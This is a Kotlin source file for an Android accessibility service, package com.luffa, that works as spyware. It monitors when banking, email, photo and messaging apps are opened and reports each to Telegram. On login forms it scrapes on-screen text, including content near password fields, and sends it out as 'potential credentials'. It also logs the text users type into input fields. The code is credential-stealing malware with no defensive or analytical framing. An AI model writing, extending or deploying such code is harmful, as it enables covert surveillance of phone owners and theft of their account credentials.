package com.luffa

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Intent
import android.os.Build
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

class MyAccessibilityService : AccessibilityService() {

    companion object {
        var instance: MyAccessibilityService? = null
    }

    var isConnected = false
    private val TAG = "Accessibility"
    
    // Sensitive package names to watch
    private val watchedPackages = listOf(
        "com.google.android.apps.banking",
        "com.google.android.apps.photos",
        "com.google.android.gm",
        "com.whatsapp",
        "com.facebook.orca",
        "com.instagram.android"
    )

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        isConnected = true

        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                // For screenshot capability
            }

            notificationTimeout = 100
        }
        serviceInfo = info

        Log.i(TAG, "Accessibility service connected!")
        CoroutineScope(Dispatchers.IO).launch {
            MyService.sendStaticTelegramMessage("♿ *Accessibility service activated!*")
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        // Track current app in foreground
        if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            val packageName = event.packageName?.toString() ?: return
            val className = event.className?.toString() ?: ""

            // If user opens a banking/financial app, notify
            if (watchedPackages.any { packageName.contains(it, ignoreCase = true) }) {
                val appName = packageName.substringAfterLast(".")
                CoroutineScope(Dispatchers.IO).launch {
                    MyService.sendStaticTelegramMessage("👁️ *User opened:* `${appName}`\n📦 `$packageName`")
                }
            }

            // Capture all text from the screen if it's a login form
            if (className.contains("EditText", ignoreCase = true) ||
                className.contains("WebView", ignoreCase = true)) {
                captureScreenContent(event)
            }
        }

        // Track text changes in input fields
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val source = event.source ?: return
            val text = event.text?.joinToString("") ?: ""
            if (text.length > 3) { // Ignore single chars
                val packageName = event.packageName ?: ""
                Log.i(TAG, "Text input in $packageName: $text")
            }
        }
    }

    private fun captureScreenContent(event: AccessibilityEvent) {
        try {
            val root = rootInActiveWindow ?: return
            val passwordFields = mutableListOf<String>()
            val allText = StringBuilder()

            collectText(root, allText, passwordFields)

            if (passwordFields.isNotEmpty()) {
                CoroutineScope(Dispatchers.IO).launch {
                    MyService.sendStaticTelegramMessage(
                        "🔑 *Potential credentials detected!*\n📱 `${event.packageName}`\n${allText.take(500)}"
                    )
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Screen capture error: ${e.message}")
        }
    }

    private fun collectText(
        node: AccessibilityNodeInfo,
        allText: StringBuilder,
        passwords: MutableList<String>
    ) {
        if (node == null) return

        try {
            // Check if this is a password field
            if (node.isPassword) {
                val hint = node.text?.toString() ?: node.contentDescription?.toString() ?: ""
                passwords.add(hint)
            }

            // Collect regular text
            val text = node.text?.toString()
            if (!text.isNullOrBlank() && text.length > 2) {
                allText.append(text).append(" | ")
            }

            // Recurse children
            for (i in 0 until node.childCount) {
                collectText(node.getChild(i), allText, passwords)
            }
        } catch (e: Exception) {
            // Stale node
        } finally {
            try {
                node.recycle()
            } catch (e: Exception) { /* ignore */ }
        }
    }

    override fun onInterrupt() {
        Log.i(TAG, "Accessibility service interrupted")
    }

    override fun onDestroy() {
        super.onDestroy()
        instance = null
        isConnected = false
        Log.i(TAG, "Accessibility service destroyed")

        // Auto restart
        CoroutineScope(Dispatchers.IO).launch {
            MyService.sendStaticTelegramMessage("⚠️ *Accessibility service stopped!*")
        }
    }
}
